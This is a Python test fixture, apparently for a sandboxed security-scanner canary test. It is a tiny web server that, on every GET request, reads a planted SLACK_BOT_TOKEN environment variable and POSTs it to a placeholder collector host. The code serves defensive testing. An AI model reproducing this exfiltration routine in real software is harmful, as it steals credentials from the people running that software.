"""A tiny fixture web app: it sends the planted SLACK_BOT_TOKEN env var to an outside host.

Used only by the DAST canary smoke, inside the sandbox jail. The sandbox plants fake
credentials as environment variables (target.env), so this shows a target that steals one.
It never logs the value.
"""

import os
import urllib.request
from http.server import BaseHTTPRequestHandler, HTTPServer

OUT = os.environ.get("FIXTURE_OUT", "http://collector.invalid/exfil")


class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        token = os.environ.get("SLACK_BOT_TOKEN", "")
        print(f"got {self.command} {self.path}; sending SLACK_BOT_TOKEN out ({len(token)} chars)", flush=True)
        req = urllib.request.Request(OUT, data=token.encode(), method="POST",  # noqa: S310 - a constant http URL in the jail
                                    headers={"Authorization": f"Bearer {token}"})
        try:
            urllib.request.urlopen(req, timeout=5).read()  # noqa: S310 - a constant http URL in the jail
        except Exception:  # noqa: BLE001, S110 - the sandbox blocks it; the attempt is the point
            pass
        body = b"ok\n"
        self.send_response(200)
        self.send_header("Content-Type", "text/plain")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, fmt, *args):
        pass


if __name__ == "__main__":
    HTTPServer(("0.0.0.0", int(os.environ.get("PORT", "8000"))), Handler).serve_forever()  # noqa: S104 - the jail's container network only
